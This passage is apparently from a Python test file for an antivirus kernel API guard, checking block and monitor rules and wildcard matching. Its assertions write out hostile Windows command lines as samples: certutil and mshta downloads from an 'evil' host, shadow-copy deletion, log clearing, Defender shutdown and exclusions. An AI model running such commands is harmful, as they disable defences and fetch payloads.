    ifeo_key = (r"hklm\software\*microsoft\windows nt\currentversion\image file execution options\*", "")
    assert ifeo_key in reg_monitor_keys
    assert (ifeo_key[0], "globalflag") not in reg_monitor_keys
    assert (ifeo_key[0], "verifierdlls") not in reg_monitor_keys
    assert (r"hklm\software\microsoft\windows nt\currentversion\schedule\taskcache*", "") in reg_monitor_keys
    assert (r"hklm\system\currentcontrolset\control\print\monitors*", "") in reg_monitor_keys
    assert (r"hklm\software\*microsoft\windows\currentversion\explorer\browser helper objects*", "") in reg_monitor_keys
    # 11th round: Startup folder redirection monitor replaces certutil decodehex.
    assert (r"\registry\*\*software\microsoft\windows\currentversion\explorer\user shell folders",
            "*startup*") in reg_monitor_keys
    assert not any(t == "certutil.exe" and v == "*-decodehex*" for t, v, _ in pc_monitors)
    # Value-specific DllName monitor retained; ServiceDll is covered by the
    # wildcard Services\* rule, so the redundant Parameters copy was dropped.
    assert (r"hklm\system\currentcontrolset\services\*\parameters", "servicedll") not in reg_monitor_keys
    assert (r"hklm\system\currentcontrolset\services\*\parameters", "dllname") in reg_monitor_keys
    assert (r"hklm\system\currentcontrolset\services\*", "servicedll") in reg_monitor_keys
    # Fused registry monitor patterns: one wildcard rule now covers both the
    # native and WOW6432Node / per-user variants.  _wc mirrors the driver's
    # case-insensitive wildcard matcher including 1.7.3 one-way separator
    # matching: a '\' in the rule matches '\' or '/' in the text, while a '/'
    # in the rule matches only '/'.
    def _wc(pattern: str, text: str) -> bool:
        p = pattern.lower()
        t = text.lower()
        prev = [False] * (len(t) + 1)
        prev[0] = True
        for pc in p:
            cur = [False] * (len(t) + 1)
            if pc == "*":
                cur[0] = prev[0]
                for j in range(1, len(t) + 1):
                    cur[j] = prev[j] or cur[j - 1]
            else:
                for j in range(1, len(t) + 1):
                    tc = t[j - 1]
                    if prev[j - 1] and (
                        pc == "?" or pc == tc or (pc == "\\" and tc == "/")
                    ):
                        cur[j] = True
            prev = cur
        return prev[len(t)]

    norm_reg_monitor_targets = {
        r["target"].lower() for r in normalized
        if r["type"] == ag.RULE_REGISTRY and r["action"] == ag.ACTION_MONITOR
    }
    fused_monitor_cases = [
        (r"\registry\machine\software\*microsoft\windows\currentversion\*run*",
         r"\Registry\Machine\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
         r"\Registry\Machine\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run"),
        (r"\registry\machine\software\*microsoft\windows\currentversion\*run*",
         r"\Registry\Machine\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Run",
         r"\Registry\Machine\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce"),
        (r"\registry\*\*classes\*clsid\*\*server32",
         r"\Registry\Machine\SOFTWARE\Classes\CLSID\{11111111-2222-3333-4444-555555555555}\InprocServer32",
         r"\Registry\Machine\SOFTWARE\Classes\WOW6432Node\CLSID\{11111111-2222-3333-4444-555555555555}\InprocServer32"),
        (r"\registry\*\*classes\*clsid\*\*server32",
         r"\Registry\User\S-1-5-21-1\Software\Classes\CLSID\{11111111-2222-3333-4444-555555555555}\InprocServer32",
         r"\Registry\Machine\SOFTWARE\Classes\CLSID\{11111111-2222-3333-4444-555555555555}\LocalServer32"),
        (r"\registry\machine\*\*firewall*",
         r"\Registry\Machine\SOFTWARE\Policies\Microsoft\WindowsFirewall\DomainProfile",
         r"\Registry\Machine\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\StandardProfile"),
        (r"\registry\machine\software\*microsoft\windows defender*",
         r"\Registry\Machine\SOFTWARE\Microsoft\Windows Defender\Exclusions",
         r"\Registry\Machine\SOFTWARE\Policies\Microsoft\Windows Defender"),
    ]
    for pattern, native_text, wow_text in fused_monitor_cases:
        assert pattern in norm_reg_monitor_targets, pattern
        assert _wc(pattern, native_text), (pattern, native_text)
        assert _wc(pattern, wow_text), (pattern, wow_text)
    assert r"\registry\user\*\software\classes\clsid\*\*server32" not in norm_reg_monitor_targets
    assert r"\registry\user\*\software\classes\ms*\curver" not in norm_reg_monitor_targets
    # W*d* fused monitor covers WinDefend, WdBoot, WdFilter and other Wd services.
    wd_pattern = r"\registry\machine\system\currentcontrolset\services\w*d*"
    assert wd_pattern in norm_reg_monitor_targets
    assert _wc(wd_pattern, r"\Registry\Machine\SYSTEM\CurrentControlSet\Services\WinDefend")
    assert _wc(wd_pattern, r"\Registry\Machine\SYSTEM\CurrentControlSet\Services\WdBoot")
    assert _wc(wd_pattern, r"\Registry\Machine\SYSTEM\CurrentControlSet\Services\WdFilter")
    # WBEM wildcard fusion covers both WBEM\ESS and Wbem\CIMOM.
    wbem_pattern = r"\registry\machine\software\microsoft\wbem\*"
    assert wbem_pattern in norm_reg_monitor_targets
    assert _wc(wbem_pattern, r"\Registry\Machine\SOFTWARE\Microsoft\WBEM\ESS\Test")
    assert _wc(wbem_pattern, r"\Registry\Machine\SOFTWARE\Microsoft\Wbem\CIMOM")
    # 9th round fusions: HKU CurrentVersion *Run* covers Run and Policies\Explorer\Run;
    # native \Registry\*\*Software... covers HKLM and HKU Command Processor AutoRun;
    # Services\* ServiceDll covers both Services\X and Services\X\Parameters.
    hku_run = r"\registry\user\*\software\microsoft\windows\currentversion\*run*"
    assert hku_run in norm_reg_monitor_targets
    assert _wc(hku_run, r"\Registry\User\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run")
    assert _wc(hku_run, r"\Registry\User\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run")
    cmd_proc = r"\registry\*\*software\microsoft\command processor"
    assert cmd_proc in norm_reg_monitor_targets
    assert _wc(cmd_proc, r"\Registry\Machine\Software\Microsoft\Command Processor")
    assert _wc(cmd_proc, r"\Registry\User\S-1-5-21-1\Software\Microsoft\Command Processor")
    assert _wc(r"\registry\machine\system\currentcontrolset\services\*",
               r"\Registry\Machine\SYSTEM\CurrentControlSet\Services\Foo\Parameters")
    sessmgr = r"\registry\machine\system\currentcontrolset\control\session manager*"
    assert sessmgr in norm_reg_monitor_targets
    assert _wc(sessmgr, r"\Registry\Machine\SYSTEM\CurrentControlSet\Control\Session Manager\Environment")
    assert _wc(sessmgr, r"\Registry\Machine\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs")
    # PA fused patterns: basename wildcards for Sense/Spp/Search targets and
    # python* caller; exefile Shell wildcard covers Open and Runas.
    assert _wc(r"sense*.exe", "SenseIR.exe") and _wc(r"sense*.exe", "SenseCncProxy.exe")
    assert _wc(r"spp*.exe", "sppsvc.exe") and _wc(r"spp*.exe", "SppExtComObj.exe")
    assert _wc(r"search*.exe", "SearchIndexer.exe") and _wc(r"search*.exe", "SearchProtocolHost.exe")
    assert _wc(r"python*.exe", "python.exe") and _wc(r"python*.exe", "pythonw.exe")
    assert _wc(r"python*.exe", "python3.12.exe")
    norm_reg_block_targets = {
        r["target"].lower() for r in normalized
        if r["type"] == ag.RULE_REGISTRY and r["action"] == ag.ACTION_BLOCK
    }
    exefile_pattern = r"\registry\user\*\software\classes\exefile\shell\*\command"
    assert exefile_pattern in norm_reg_block_targets
    assert _wc(exefile_pattern, r"\Registry\User\S-1-5-21-1\Software\Classes\exefile\Shell\Open\command")
    assert _wc(exefile_pattern, r"\Registry\User\S-1-5-21-1\Software\Classes\exefile\Shell\Runas\command")
    # PA fused Temp caller pattern matches both staging directories.
    assert _wc(r"*\temp\*", r"C:\Windows\Temp\dropper.exe")
    assert _wc(r"*\temp\*", r"C:\Users\test\AppData\Local\Temp\dropper.exe")
    thread_monitors = {(r["caller"].lower(), r["target"].lower())
                       for r in rules if r["type"] == "thread_create"}
    assert ("*\\temp\\*", "*") in thread_monitors
    assert ("*\\users\\public\\*", "*") in thread_monitors
    assert ("*\\appdata\\*", "*") in thread_monitors
    assert ("*\\downloads\\*", "*") in thread_monitors
    assert ("*", "*lsa*.exe") in thread_monitors
    assert ("*", "*winlogon.exe") in thread_monitors
    assert ("*", "*services.exe") in thread_monitors
    assert ("*", "*wininit.exe") in thread_monitors
    assert ("*", "*csrss.exe") in thread_monitors
    assert ("*", "*mp*.exe") in thread_monitors
    # Thread target basename wildcards cover sibling credential/Defender processes.
    assert _wc(r"*lsa*.exe", "lsass.exe") and _wc(r"*lsa*.exe", "lsaiso.exe")
    assert _wc(r"*mp*.exe", "MsMpEng.exe")
    assert _wc(r"*mp*.exe", "MpCmdRun.exe") and _wc(r"*mp*.exe", "MpDefenderCoreService.exe")
    # PowerShell target wildcard covers Desktop + 7 + ISE without matching
    # unrelated p...sh...exe names such as photoshop.exe / publish.exe.
    pw_pattern = r"p*w*sh*.exe"
    assert _wc(pw_pattern, "powershell.exe") and _wc(pw_pattern, "pwsh.exe")
    assert _wc(pw_pattern, "powershell_ise.exe")
    assert not _wc(pw_pattern, "photoshop.exe") and not _wc(pw_pattern, "publish.exe")
    # Sense narrow: exact MsSense.exe only; unrelated "sense" names are ignored.
    sense_pattern = r"*mssense.exe*"
    assert _wc(sense_pattern, "taskkill /f /im MsSense.exe")
    assert not _wc(sense_pattern, "taskkill /im MySenseApp.exe /f")
    assert not _wc(sense_pattern, "taskkill /im SenseHelper.exe /f")
    # certutil block covers inline/-split URL cache downloads and rejects safe queries.
    cert_pattern = r"*urlcache*://*"
    assert _wc(cert_pattern, "certutil -urlcache -f http://x/a.exe a.exe")
    assert _wc(cert_pattern, "certutil /urlcache -f http://x/a.exe a.exe")
    assert _wc(cert_pattern, "certutil -urlcache -split -f https://x/a.exe")
    assert _wc(cert_pattern, "certutil -urlcache -split -f ftp://x/a.exe")
    assert not _wc(cert_pattern, "certutil -hashfile C:\\Windows\\notepad.exe SHA256")
    # net1.exe alias covered by net*.exe without losing net.exe.
    net_pattern = r"net*.exe"
    assert _wc(net_pattern, "net.exe") and _wc(net_pattern, "net1.exe")
    # PowerShell service-cmdlet tamper patterns: only the tamper verbs match.
    assert _wc(r"*stop-service*w*defend*", "powershell -Command Stop-Service WinDefend -Force")
    assert _wc(r"*stop-service*w*defend*", "pwsh -Command Stop-Service -Name WinDefend -Force")
    assert _wc(r"*stop-service*w*defend*",
               "powershell -Command Stop-Service -DisplayName 'Windows Defender Antivirus Service' -Force")
    assert _wc(r"*stop-service*w*defend*",
               "powershell -Command Stop-Service -DisplayName 'Windows Defender Firewall' -Force")
    assert _wc(r"*set-service*w*defend*disabled*",
               "powershell -Command Set-Service -DisplayName 'Windows Defender Firewall' -StartupType Disabled")
    assert _wc(r"*set-service*disabled*w*defend*",
               "powershell -Command Set-Service -StartupType Disabled -DisplayName 'Windows Defender Firewall'")
    assert not _wc(r"*set-service*w*defend*disabled*",
                   "powershell -Command Set-Service WinDefend -StartupType Automatic")
    assert not _wc(r"*stop-service*w*defend*", "powershell -Command Stop-Service Spooler")
    assert not _wc(r"*stop-service*w*defend*", "powershell -Command Get-Service WinDefend")
    # Round 15 URL scheme / UNC coverage.
    assert _wc(r"*://*", "mshta https://evil/x.hta")
    assert _wc(r"*://*", "mshta ftp://evil/x.hta")
    assert not _wc(r"*://*", r"mshta C:\Users\a\x.hta")
    assert _wc(r"*\\*", r"mshta \\evil\share\x.hta")
    assert not _wc(r"*\\*", r"mshta C:\Users\a\x.hta")
    assert _wc(r"*?i:*://*", 'regsvr32 /i:"ftp://x/a.sct" scrobj.dll')
    assert _wc(r"*?i:*://*", "regsvr32 -i:https://x/a.sct scrobj.dll")
    assert not _wc(r"*?i:*://*", r"regsvr32 /i:C:\Windows\a.scr scrobj.dll")
    # Round 16: rule backslashes also match forward-slash paths (one-way).
    assert _wc(r"*\users\public\*", "mshta C:/Users/Public/evil.hta")
    assert _wc(r"*\downloads\*", "powershell -File C:/Users/a/Downloads/x.ps1")
    assert _wc(r"*\windows\temp\*", "schtasks /create /tr C:/Windows/Temp/x.exe")
    assert _wc(r"*\\*", "mshta //evil/share/x.hta")
    assert _wc(r"*\\*", "regsvr32 //evil/share/x.dll")
    assert _wc(r"*\\*", "rundll32 //evil/share/x.dll,Entry")
    # One-way: a rule '/' switch never matches a path backslash.
    assert not _wc(r"*/clear*", r"auditpol /restore /file:C:\clear-backup.csv")
    assert _wc(r"*/clear*", "/clear /y")
    assert not _wc(r"*/users/public/*", r"C:\Users\Public\x")
    assert _wc(r"*stop*w*defend*", 'net stop "Windows Defender Antivirus Service"')
    assert not _wc(r"*stop*w*defend*", "net stop Spooler")
    # Round 16: Winlogon monitor trailing wildcard covers subkeys too.
    assert _wc(r"\registry\machine\software\microsoft\windows nt\currentversion\winlogon*",
               r"\Registry\Machine\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify")
    # Round 15: Add/Set/Remove-MpPreference exclusion families are monitored.
    for cmd in ("powershell Add-MpPreference -ExclusionPath C:\\x",
                "powershell Set-MpPreference -ExclusionExtension .exe",
                "pwsh Remove-MpPreference -ExclusionProcess foo.exe"):
        assert _wc(r"*mppreference*exclusion*", cmd)
    assert not _wc(r"*mppreference*exclusion*", "powershell Get-MpPreference")
    # net /add fusion: both user and group additions still match, netstat does not.
    assert _wc(r"* /add*", "net1 user test P@ss /add")
    assert _wc(r"* /add*", "net localgroup administrators test /add")
    assert not _wc(r"* /add*", "netstat -ano")
    for disabled_cmd in (
        'powershell -Command "Set-Service -Name WinDefend -StartupType Disabled"',
        'pwsh -Command "Set-Service -StartupType Disabled -Name WinDefend"',
    ):
        assert (_wc(r"*set-service*windefend*disabled*", disabled_cmd)
                or _wc(r"*set-service*disabled*windefend*", disabled_cmd))
    # Legitimate repair/query operations must not match the tightened block.
    for safe_cmd in (
        "powershell -Command Start-Service WinDefend",
        "powershell -Command Get-Service WinDefend",
        'powershell -Command "Set-Service -Name WinDefend -StartupType Automatic"',
        'powershell -Command "Set-Service -Name WinDefend -Status Running"',
    ):
        for pat in (r"*set-service*windefend*disabled*",
                    r"*set-service*disabled*windefend*",
                    r"*set-service*windefend*stop*"):
            assert not _wc(pat, safe_cmd), (pat, safe_cmd)
    assert _wc(r"*set-service*windefend*stop*",
               'powershell -Command "Set-Service -Name WinDefend -Status Stopped"')
    # Round 14 FP fixes.
    assert _wc(r"*delete*shadows *", "vssadmin delete shadows /all /quiet")
    assert not _wc(r"*delete*shadows *", "vssadmin delete shadowstorage /for=C: /on=D:")
    assert _wc(r"*/clear*", "auditpol /clear /y")
    assert _wc(r"*/clear*", r"C:\Windows\System32\auditpol.exe /clear /y")
    assert not _wc(r"*/clear*", r'auditpol /restore /file:C:\clear-backup.csv')
    assert not _wc(r"*/clear*", "auditpol /set /subcategory:Logon /success:enable")
    # Round 14 detection fixes.
    assert _wc(r"*netfirewallprofile*enabled*false*",
               "Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False")
    assert not _wc(r"*netfirewallprofile*enabled*false*",
                   "Set-NetFirewallProfile -Enabled True")
    assert not _wc(r"*net.firewallprofile*enabled*false*",
                   "Set-NetFirewallProfile -Enabled False")
    assert _wc(r"* cl*", "wevtutil cl Security")
    assert _wc(r"* cl*", "wevtutil clear-log Security")
    assert not _wc(r"* cl*", "wevtutil qe System /f:text")
    assert _wc(r"*iex*", "powershell -c iex (New-Object Net.WebClient).DownloadString('http://x')")
    assert not _wc(r"*iex*", "powershell -Command Get-Process")
    # WMIC process launch of encoded PowerShell (Desktop/7/ISE) is blocked.
    wmic_pattern = r"*process*call*create*p*w*sh* -enc*"
    assert _wc(wmic_pattern, 'wmic process call create "powershell -enc SQBFAF"')
    assert _wc(wmic_pattern, 'wmic process call create "powershell.exe -NoProfile -EncodedCommand SQBFAF"')
    assert _wc(wmic_pattern, 'wmic process call create "pwsh -enc SQBFAF"')
    assert not _wc(wmic_pattern, "wmic process call create notepad.exe")
    usf = (r"\Registry\*\*Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders").lower()
    assert usf in norm_reg_monitor_targets
    assert _wc(usf, r"\Registry\Machine\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders")
    assert _wc(usf, r"\Registry\User\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders")
    image_monitors = {(r["target"].lower(), r["value"]) for r in rules if r["type"] == "kernel_image"}
    assert len(image_monitors) == 8
    # Round 16 fusion: "" matches both kernel and user image kinds.
    assert (r"*\users\public\*", "") in image_monitors
    assert (r"*\downloads\*", "") in image_monitors
    assert (r"*\windows\temp\*", "user") in image_monitors
    assert (r"*\temp\*", "kernel") in image_monitors
    assert (r"*\appdata\*", "kernel") in image_monitors
    assert (r"*\programdata\*", "kernel") in image_monitors
    assert (r"*\users\public\*", "user") not in image_monitors
    assert (r"*\users\public\*", "kernel") not in image_monitors
    hive_targets = {
        r"\Registry\Machine\SAM*", r"\Registry\Machine\SECURITY*",
        r"\Registry\Machine\SYSTEM*", r"\Registry\*",
    }
    key_targets = {
        r"\Registry\Machine\SAM*", r"\Registry\Machine\SECURITY*",
        r"\Registry\Machine\SYSTEM*",
    }
    hive_rules = [r for r in normalized if r["type"] == ag.RULE_REGISTRY
                  and r["action"] == ag.ACTION_BLOCK and r["target"] in hive_targets]
    # Fusion: 3 hives x (save_key + replace_key + set_information_key) collapse
    # into 3 multi-operation rules; 3 load_key rules stay separate.
    assert len(hive_rules) == 6
    fused_key_rules = [r for r in hive_rules if r["target"] in key_targets]
    assert len(fused_key_rules) == 3
    fused_ops = (ag.REG_OP_SAVE_KEY | ag.REG_OP_REPLACE_KEY
                 | ag.REG_OP_SET_INFORMATION_KEY)
    assert all(r["operations"] == fused_ops for r in fused_key_rules)
    assert {r["target"] for r in fused_key_rules} == key_targets
    # No standalone metadata-only or single-operation save/replace rules remain.
    assert not any(r["type"] == ag.RULE_REGISTRY and r["action"] == ag.ACTION_BLOCK
                   and r["operations"] == ag.REG_OP_SET_INFORMATION_KEY for r in normalized)
    assert not any(r["type"] == ag.RULE_REGISTRY and r["action"] == ag.ACTION_BLOCK
                   and r["target"] in key_targets
                   and r["operations"] in (ag.REG_OP_SAVE_KEY, ag.REG_OP_REPLACE_KEY)
                   for r in normalized)
    load_rules = [r for r in hive_rules if r["target"] == r"\Registry\*"]
    assert len(load_rules) == 3
    assert all(r["operations"] == ag.REG_OP_LOAD_KEY for r in load_rules)
    assert {r["value"] for r in load_rules} == {
        r"*\Temp\*", r"*\Users\Public\*", r"*\Downloads\*",
    }
    # Defensive copy: caller mutations never leak into module state.
    rules[0]["target"] = "tampered.exe"
    assert builtin_system_rules()[0]["target"] == "lsass.exe"


def test_service_rejects_old_256_slot_driver():
    fake = FakeApiGuardClient(version={
        "driver_version": "1.7.3", "max_rules": 256})
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False)
    assert status["owned"] is False and status["compatible"] is False
    assert status["conflict"] == "driver_version_rule_capacity_too_small"
    assert "256 rule slots" in status["last_error"]
    assert "512-slot driver 1.8.1+ required" in status["last_error"]
    assert "set_rules" not in fake.calls and fake.closed is True


def test_round17_capacity_and_new_rules():
    import fnmatch

    rules = builtin_system_rules()
    assert len(rules) == 335 <= ag.MAX_OWNER_RULES == 480
    assert ag.MAX_RULES == 512 and ag.MAX_RULES - ag.MAX_OWNER_RULES == 32
    assert ag.MAX_RULES - len(rules) == 177

    # Round 17: Defender for Endpoint sensor is a core full-mask block target.
    core = {r["target"].lower(): r for r in rules
            if r["type"] == "process_access" and r["action"] == "block"
            and r["target"].lower() != "*"}
    assert core["mssense.exe"]["access_mask"] == rulepack.PROCESS_STRIP_MASK
    assert core["mssense.exe"]["caller"] == "*"

    reg_blocks = {r["target"].lower() for r in rules
                  if r["type"] == "registry" and r["action"] == "block"}
    for target in (
        r"hklm\software\classes\exefile\shell\*\command",
        r"hklm\software\classes\ms-msdt\shell\open\command",
        r"hklm\software\classes\search-ms\shell\open\command",
        r"hklm\software\classes\folder\shell\open\command",
    ):
        assert target in reg_blocks
    value_blocks = {(r["target"].lower(), r["value"].lower()): r
                    for r in rules if r["type"] == "registry"
                    and r["action"] == "block" and r["value"]}
    enable_lua = value_blocks[(r"hklm\software\microsoft\windows\currentversion\policies\system",
                               "enablelua")]
    assert enable_lua["operations"] == ["set_value"]
    run_as_ppl = value_blocks[(r"hklm\system\currentcontrolset\control\lsa",
                               "runasppl*")]
    assert run_as_ppl["operations"] == ["set_value"]

    pc_blocks = {(r["target"].lower(), r["value"].lower())
                 for r in rules if r["type"] == "process_create"
                 and r["action"] == "block" and r["caller"] == "*"}
    for target, value in (
        ("sc.exe", "*stop*mpssvc*"),
        ("sc.exe", "*delete*mpssvc*"),
        ("sc.exe", "*config*mpssvc*start*=*disabled*"),
        ("sc.exe", "*stop*sense*"),
        ("sc.exe", "*config*sense*start*=*disabled*"),
        ("net*.exe", "*stop*mpssvc*"),
        ("net*.exe", "*stop*wscsvc*"),
        ("net*.exe", "*stop*sense*"),
        ("taskkill.exe", "*senseir.exe*"),
        ("taskkill.exe", "*nissrv.exe*"),
        ("p*w*sh*.exe", "*stop-service*mpssvc*"),
        ("p*w*sh*.exe", "*set-service*mpssvc*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*mpssvc*"),
        ("p*w*sh*.exe", "*stop-service*firewall*"),
        ("p*w*sh*.exe", "*set-service*firewall*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*firewall*"),
        ("p*w*sh*.exe", "*stop-service*wscsvc*"),
        ("p*w*sh*.exe", "*set-service*wscsvc*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*wscsvc*"),
        ("p*w*sh*.exe", "*stop-service*sense*"),
        ("p*w*sh*.exe", "*set-service*sense*disabled*"),
        ("p*w*sh*.exe", "*set-service*disabled*sense*"),
        ("wmic.exe", "*process*call*create*mshta*"),
        ("wmic.exe", "*process*call*create*rundll32*"),
        ("wmic.exe", "*process*call*create*regsvr32*"),
        ("wmic.exe", "*process*call*create*script.exe*"),
    ):
        assert (target, value) in pc_blocks, (target, value)

    # Display-name coverage for Set-Service and PowerShell firewall tamper.
    assert fnmatch.fnmatchcase(
        'powershell -Command Set-Service -DisplayName "Windows Defender Firewall" '
        '-StartupType Disabled'.lower(), "*set-service*w*defend*disabled*")
    assert fnmatch.fnmatchcase(
        'powershell -Command Stop-Service -DisplayName "Windows Defender Firewall" -Force'.lower(),
        "*stop-service*firewall*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Set-Service -Name WinDefend -StartupType Automatic".lower(),
        "*set-service*w*defend*disabled*")
    assert not fnmatch.fnmatchcase(
        "powershell -Command Stop-Service Spooler".lower(), "*stop-service*mpssvc*")

    pc_monitors = {(r["target"].lower(), r["value"].lower())
                   for r in rules if r["type"] == "process_create"
                   and r["action"] == "monitor"}
    for target, value in (
        ("wmic.exe", "*process*call*create*"),
        ("schtasks.exe", "* /create*"),
        ("certutil.exe", "*://*"),
        ("bitsadmin.exe", "*transfer*"),
        ("p*w*sh*.exe", "*windowstyle hidden*"),
        ("p*w*sh*.exe", "*downloadstring*"),
        ("p*w*sh*.exe", "*downloadfile*"),
    ):
        assert (target, value) in pc_monitors, (target, value)
    image_monitors = {(r["target"].lower(), r["value"]) for r in rules
                      if r["type"] == "kernel_image"}
    assert (r"*\programdata\*", "kernel") in image_monitors
    thread_targets = {r["target"].lower() for r in rules
                      if r["type"] == "thread_create"}
    for target in ("*sense*.exe", "*securityhealthservice.exe",
                   "*smartscreen.exe", "*logonui.exe", "*consent.exe", "*dwm.exe"):
        assert target in thread_targets


def test_service_start_claims_system_tenant_and_uploads_builtin_rules():
    fake = FakeApiGuardClient()
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False, mode="monitor", poll_interval=0.1)
    assert status["owned"] is True and status["running"] is False
    assert status["tenant"] == "system" and status["owner_id"] == 0
    assert fake.open_fallback is False
    assert fake.anchor_pid == os.getpid()
    assert fake.mode == "monitor"
    assert len(fake.rules) == 335
    assert fake.rules[0]["owner_id"] == ag.OWNER_SYSTEM
    assert status["builtin_rule_count"] == 335
    assert status["rule_count"] == 335
    assert status["max_rules"] == 512 and status["max_owner_rules"] == 480
    assert status["reserved_rules"] == 32
    assert status["events_per_owner"] == 64
    assert status["callback_mask"] == 0x3F
    # start must drain stale events of its own tenant only after uploading rules.
    assert fake.calls.index("set_anchor:%d" % os.getpid()) < fake.calls.index("set_rules")
    assert fake.calls.index("set_rules") < fake.calls.index("clear_events")


def test_service_refuses_existing_other_anchor_without_mutating():
    fake = FakeApiGuardClient(anchor_pid=99999)
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False)
    assert status["owned"] is False and status["compatible"] is True
    assert "system_tenant_anchored_by_other_pid:99999" == status["conflict"]
    for forbidden in ("set_rules", "clear_rules", "clear_events"):
        assert forbidden not in fake.calls
    assert not any(c.startswith("set_mode") or c.startswith("set_anchor") for c in fake.calls)
    assert fake.closed is True


def test_service_rejects_legacy_single_tenant_driver():
    fake = FakeApiGuardClient(version={"driver_version": "1.1.0", "max_owners": 1,
                                        "events_per_owner": 128})
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False)
    assert status["owned"] is False and status["compatible"] is False
    assert status["conflict"] == "driver_version_not_multi_tenant"
    assert "1.1.0" in status["last_error"]
    assert "set_rules" not in fake.calls and fake.closed is True


def test_service_open_denied_reports_not_admin_or_unavailable():
    fake = FakeApiGuardClient(fail_open=ag.ERROR_ACCESS_DENIED)
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False)
    assert status["available"] is False and status["owned"] is False
    assert status["conflict"] == "driver_not_available_or_not_admin"
    assert "open denied" in status["last_error"]
    assert fake.closed is True


def test_service_capacity_conflict_rolls_back_only_own_tenant():
    fake = FakeApiGuardClient(fail_set_rules=1450)
    service = KernelApiGuardService(client_factory=lambda: fake)
    status = service.start(start_thread=False, mode="block")
    assert status["owned"] is False
    assert status["conflict"] == "shared_rule_capacity_exhausted"
    # Rollback is scoped to this client (owner 0) and never touches partner state.
    assert "set_rules" in fake.calls
    assert "set_mode:monitor" in fake.calls
    assert "clear_rules" in fake.calls
    assert "clear_events" in fake.calls
    assert "set_anchor:0" in fake.calls
    assert fake.closed is True


def test_service_poll_mode_refresh_rules_and_stop_cleanup():
    fake = FakeApiGuardClient()
    service = KernelApiGuardService(client_factory=lambda: fake)
    assert service.start(mode="monitor", poll_interval=0.1, start_thread=False)["owned"]
    fake.events.extend([
        _kernel_process_event(),
        _kernel_process_event(type="registry", target="HKLM\\Software\\Test",
                              extra="Val", action="monitor", blocked=False,
                              result_status=0),
    ])
    events = service.poll_once()
    assert len(events) == 2 and events[0]["type"] == "process_access"
    status = service.status()
    assert status["stats"]["events"] == 2 and status["stats"]["polls"] == 1
    assert status["event_dropped"] == 0
    assert status["blocked_total"] == 1
    assert service.apply_mode("block")["mode"] == "block"
    assert fake.mode == "block"
    custom = [{"type": "registry", "action": "monitor", "caller": "*",
               "target": r"HKCU\Software\Custom", "operations": ["set_value"]}]
    refreshed = service.refresh_rules(custom)
    assert refreshed["rule_count"] == 1 and refreshed["builtin_rule_count"] == 1
    assert fake.rules[0]["target"].lower().startswith("\\registry\\user\\")
    stopped = service.stop()
    assert stopped["owned"] is False and stopped["running"] is False
    assert fake.mode == "monitor" and fake.rules == [] and fake.anchor_pid == 0
    assert fake.closed is True
    assert service.poll_once() == []
    # Calling stop again is safe and must not touch the fake client again.
    count = len(fake.calls)
    service.stop()
    assert len(fake.calls) == count


def test_kernel_event_mapping_and_audit_event_validate():
    raw = _kernel_process_event()
    api = kernel_event_to_api_call(raw)
    assert api["source"] == "dreamav-api-guard-kernel"
    assert api["api"] == "NtOpenProcess"
    assert api["pid"] == 4321 and api["target_pid"] == 500
    assert api["target_image"].endswith("lsass.exe")
    assert api["desired_access"] == 0x1010 and api["blocked"] is True
    assert api["object"]["kernel_guard_owner"] == "system"
    audit = kernel_event_audit(raw)
    p.validate_event(audit)
    assert audit["action"] == "kernel_api_guard_blocked"
    assert audit["severity"] == "high" and audit["verdict"] == "malicious"
    assert audit["source"] == "dreamav-api-guard-kernel"
    assert "guard:kernel_api_guard:system" in audit["labels"]
    assert audit["object"]["blocked"] is True

    would = _kernel_process_event(blocked=False, result_status=0,
                                  applied_access=0x1010, flags=ag.EVENT_FLAG_WOULD_BLOCK << 8,
                                  flag_names=["would_block"])
    audit_would = kernel_event_audit(would)
    assert audit_would["action"] == "kernel_api_guard_would_block"
    assert audit_would["verdict"] == "suspicious"
    api_would = kernel_event_to_api_call(would)
    assert api_would["blocked"] is False and api_would["desired_access"] == 0x1010

    registry = kernel_event_to_api_call(_kernel_process_event(
        type="registry", action="monitor", owner_id=1, owner="partner",
        target="HKLM\\Software\\Run", extra="Evil", blocked=False))
    assert registry["api"] == "NtSetValueKey"
    assert registry["registry_path"] == "HKLM\\Software\\Run"
    assert registry["value_name"] == "Evil"
    assert registry["object"]["kernel_guard_owner_id"] == 1
    create = kernel_event_to_api_call(_kernel_process_event(
        type="process_create", extra="powershell.exe -enc AAAA"))
    assert create["api"] == "NtCreateUserProcess"
    assert create["command_line"] == "powershell.exe -enc AAAA"
    assert kernel_event_to_api_call({"type": "unknown"}) is None


def test_kernel_registry_hive_event_mapping_and_audit():
    hive_file = r"\??\C:\Users\Public\evil.hiv"
    cases = [
        ("load_key", "NtLoadKey", hive_file, "", "hive_file"),
        ("unload_key", "NtUnloadKey", "", "", "hive_file"),
        ("replace_key", "NtReplaceKey", hive_file, "", "hive_file"),
        ("save_key", "NtSaveKey", hive_file, "", "hive_file"),
        ("restore", "NtRestoreKey", hive_file, "", "hive_file"),
        ("set_security", "NtSetKeySecurity", "", "", ""),
        ("rename_key", "NtRenameKey", "NewKeyName", "NewKeyName", "new_name"),
    ]
    for op_name, api_name, extra, new_name, field in cases:
